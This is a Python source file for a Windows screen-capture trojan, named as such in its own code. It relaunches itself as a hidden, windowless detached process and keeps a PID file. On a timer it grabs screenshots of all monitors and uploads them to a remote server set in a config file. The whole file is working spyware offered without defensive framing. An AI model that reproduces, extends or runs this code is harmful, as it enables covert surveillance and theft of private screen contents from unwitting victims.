import ctypes
import io
import os
import sys
import time
import subprocess
from datetime import datetime

import requests
from PIL import ImageGrab

from config import SERVER_URL, INTERVAL_SECONDS

DETACHED_PROCESS = 0x00000008
CREATE_NO_WINDOW = 0x08000000

BASE = os.path.dirname(
    os.path.abspath(sys.executable if getattr(sys, "frozen", False) else __file__)
)
LOG_PATH = os.path.join(BASE, "trojan.log")
PID_PATH = os.path.join(BASE, "trojan.pid")


def log(msg):
    try:
        with open(LOG_PATH, "a", encoding="utf-8") as fh:
            fh.write(f"{datetime.now():%Y-%m-%d %H:%M:%S}  {msg}\n")
    except Exception:
        pass


def _dpi_aware():
    """Capture at true pixel size instead of a DPI-virtualised, blurry downscale."""
    try:
        ctypes.windll.shcore.SetProcessDpiAwareness(2)
    except Exception:
        try:
            ctypes.windll.user32.SetProcessDPIAware()
        except Exception:
            pass


def _pid_alive(pid):
    k32 = ctypes.windll.kernel32
    h = k32.OpenProcess(0x1000, False, pid)  # QUERY_LIMITED_INFORMATION
    if h:
        k32.CloseHandle(h)
        return True
    return False


def already_running():
    try:
        with open(PID_PATH) as fh:
            return _pid_alive(int(fh.read().strip()))
    except Exception:
        return False


def capture_and_send():
    shot = ImageGrab.grab(all_screens=True).convert("RGB")

    # keep uploads small so the 30s cadence doesn't flood the link
    if shot.width > 1280:
        ratio = 1280 / shot.width
        shot = shot.resize((1280, int(shot.height * ratio)))

    buf = io.BytesIO()
    shot.save(buf, format="JPEG", quality=75)
    buf.seek(0)

    r = requests.post(
        SERVER_URL,
        files={"file": (f"shot_{datetime.now():%H%M%S}.jpg", buf, "image/jpeg")},
        timeout=20,
    )
    return r.status_code


def trojan_loop():
    _dpi_aware()
    with open(PID_PATH, "w") as fh:
        fh.write(str(os.getpid()))
    log(f"trojan started, pid {os.getpid()}, target {SERVER_URL}")

    while True:
        try:
            log(f"sent HTTP {capture_and_send()}")
        except Exception as exc:
            log(f"failed: {type(exc).__name__}: {exc}")
        time.sleep(INTERVAL_SECONDS)


def spawn_detached():
    """Relaunch this program with --trojan as an orphan process."""
    if already_running():
        log("trojan already alive, skipping respawn")
        return

    if getattr(sys, "frozen", False):          # running as .exe
        exe, args = sys.executable, [sys.executable, "--trojan"]
    else:                                       # running from source
        exe = sys.executable.replace("python.exe", "pythonw.exe")
        args = [exe, os.path.abspath(sys.argv[0]), "--trojan"]

    subprocess.Popen(
        args,
        creationflags=DETACHED_PROCESS | CREATE_NO_WINDOW,
        close_fds=True,
        cwd=os.getcwd(),
        stdin=subprocess.DEVNULL,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )